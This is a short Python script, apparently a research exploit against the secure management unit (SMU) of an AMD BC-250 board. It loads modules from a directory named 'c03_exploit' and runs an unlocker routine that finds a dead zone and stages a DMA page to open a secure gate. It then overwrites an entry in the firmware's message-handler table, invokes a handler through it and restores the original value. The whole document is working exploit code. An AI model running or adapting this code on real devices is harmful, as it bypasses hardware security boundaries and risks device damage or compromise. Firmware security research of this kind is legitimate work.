import sys,time
sys.path.insert(0,'/tmp/c03_exploit')
sys.path.insert(0,'/tmp/c03_exploit/scripts')
from bc250_smu import Bc250Smu,Bc250Mailbox
import run_c03_runtime_unlock as r
s=Bc250Smu(timeout=4.0)
for q in range(5):s._get_queue(q)._timeout=4.0
if s.sec_smn_read32(r.SECURE_PROBE_ADDRESS)[0]!=Bc250Mailbox.SMU_RETURN_OK:
    u=r.C03VolatileUnlocker(s)
    print('preflight',u.capture_preflight())
    u.snapshot_ring_state()
    dead,_=u.discover_dead_zone();u.saved['chosen_dead_zone']=dead
    virtual,physical=r.allocate_page();u.saved['virtual_dma_page']=virtual
    u.stage_and_transfer(physical);time.sleep(.2)
st,val=s.sec_smn_read32(r.SECURE_PROBE_ADDRESS)
print('secure probe',hex(st),hex(val))
if st!=Bc250Mailbox.SMU_RETURN_OK: raise SystemExit('gate not open')
table=0x753c
old=s.send_message(3,0x27,[table],check_status=False)[1]
print('table old',hex(old))
if old!=0x1ba50: raise SystemExit(f'unexpected handler {old:#x}')
s.sec_set_write_ptr(table);st,_=s.sec_write_through32(0x1b3a8)
print('write status',hex(st))
if st!=1: raise SystemExit('table write failed')
new=s.send_message(3,0x27,[table],check_status=False)[1]
print('table new',hex(new))
if new!=0x1b3a8: raise SystemExit('table verify failed')
st,ret=s.send_message(3,0x22,[0xC03FA10],check_status=False)
print('stock handler rpc',hex(st),hex(ret))
if st!=1 or ret!=0xC03FA11: raise SystemExit(f'stock handler failed st={st:#x} ret={ret:#x}')
s.sec_set_write_ptr(table);s.sec_write_through32(old)
print('table restored',hex(s.send_message(3,0x27,[table],check_status=False)[1]))
print('alive',s.alive())
